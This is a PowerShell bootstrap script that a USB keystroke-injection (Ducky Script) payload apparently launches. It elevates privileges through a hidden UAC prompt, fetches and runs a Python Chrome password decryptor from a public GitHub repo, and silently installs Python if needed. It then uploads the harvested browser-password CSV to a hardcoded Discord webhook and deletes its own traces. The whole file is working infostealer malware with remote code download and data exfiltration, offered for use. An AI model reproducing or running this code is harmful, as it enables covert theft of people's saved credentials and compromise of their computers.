# ============================================================
#  b.ps1 - bootstrap for decrypt_chrome_password.py
#  Repo: Azefayer/payloads_pass  (branch main, public)
#  Called from the Ducky Script via:
#    "iex (iwr '<raw>/b.ps1' -UseB).Content"
# ============================================================
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 } catch {}   # TLS 1.2

$Raw     = 'https://raw.githubusercontent.com/Azefayer/payloads_pass/main'
$Work    = Join-Path $env:TEMP 'bpcache'
$Csv     = Join-Path $env:TEMP 'browser_passwords.csv'
$Log     = Join-Path $Work 'run.log'
$Webhook = 'https://discord.com/api/webhooks/1553158762146041956/PGO6wrvCz1_pNBOuXiMfzRDLRXJyC-pBBneV1mmxEssVQV0LboI4uAyhxrBjr_FkT9nW'
$Elevate = $true       # one UAC prompt: needed for Chrome/Edge/Brave v20 keys

New-Item -ItemType Directory -Force -Path $Work | Out-Null

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object -TypeName Security.Principal.WindowsPrincipal -ArgumentList $id).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

function New-Wc {
    $wc = New-Object Net.WebClient
    try {
        $wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        $wc.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
    } catch {}
    return $wc
}

# Returns @('python.exe') or @('py.exe','-3'); empty if no working Python
# (guards against the Microsoft Store python.exe stub).
function Get-Launcher {
    $cands = @()
    $c = Get-Command python.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source) }
    $c = Get-Command py.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source, '-3') }
    foreach ($lc in $cands) {
        $exe = $lc[0]
        $pre = @()
        if ($lc.Count -gt 1) { $pre = $lc[1..($lc.Count - 1)] }
        $o = & $exe @pre -c "print(1)" 2>$null
        if ($LASTEXITCODE -eq 0 -and ("$o".Trim() -eq '1')) { return @($lc) }
    }
    return @()
}

# --- one-time elevation (hidden child, same user) -------------
if ($Elevate -and -not (Test-Admin)) {
    $self = Join-Path $Work 'b.ps1'
    (New-Wc).DownloadString("$Raw/b.ps1") | Set-Content -Path $self -Encoding UTF8
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList @(
        '-NoProfile', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass',
        '-File', ('"' + $self + '"'))
    exit
}

# --- fetch the python payload ---------------------------------
$Py = Join-Path $Work 'bp.py'
(New-Wc).DownloadFile("$Raw/decrypt_chrome_password.py", $Py)

# --- Python: reuse, else silent per-machine install -----------
$cmd = @(Get-Launcher)   # @() keeps a single-item result as an array
if ($cmd.Count -eq 0) {
    $inst = Join-Path $Work 'pysetup.exe'
    (New-Wc).DownloadFile(
        'https://www.python.org/ftp/python/3.12.8/python-3.12.8-amd64.exe', $inst)
    Start-Process $inst -Wait -ArgumentList '/quiet', 'InstallAllUsers=1',
        'PrependPath=1', 'Include_pip=1', 'Include_launcher=1'
    $env:Path = [Environment]::GetEnvironmentVariable('Path', 'Machine') + ';' +
                [Environment]::GetEnvironmentVariable('Path', 'User')
    $cmd = @(Get-Launcher)   # @() keeps a single-item result as an array
}
if ($cmd.Count -eq 0) { exit }

$exe = $cmd[0]
$pre = @()
if ($cmd.Count -gt 1) { $pre = $cmd[1..($cmd.Count - 1)] }

# --- dependencies (silent, wheels only) -----------------------
& $exe @pre -c "import win32crypt, Cryptodome" 2>$null | Out-Null
if ($LASTEXITCODE -ne 0) {
    & $exe @pre -m pip --version 2>$null | Out-Null
    if ($LASTEXITCODE -ne 0) { & $exe @pre -m ensurepip --upgrade 2>$null | Out-Null }
    & $exe @pre -m pip install --quiet --disable-pip-version-check --no-input `
        --only-binary :all: pywin32 pycryptodomex 2>$null | Out-Null
}

# --- run ------------------------------------------------------
& $exe @pre $Py $Csv *> $Log

# --- exfil: full CSV as Discord attachment --------------------
if ($Webhook -and (Test-Path $Csv)) {
    $curl = Join-Path $env:SystemRoot 'System32\curl.exe'
    if (Test-Path $curl) {
        & $curl -s --max-time 20 -F "file=@$Csv" $Webhook | Out-Null
    } else {
        try {
            $t = Get-Content $Csv -Raw
            if ($t.Length -gt 1900) { $t = $t.Substring(0, 1900) + "`n..." }
            $j = @{ content = $t } | ConvertTo-Json -Compress
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $j `
                -ContentType 'application/json' | Out-Null
        } catch {}
    }
}

# --- tidy up (CSV + log stay, scripts go) ---------------------
@($Py, $inst, (Join-Path $Work 'b.ps1')) |
    Where-Object { $_ -and (Test-Path $_) } |
    Remove-Item -Force -ErrorAction SilentlyContinue
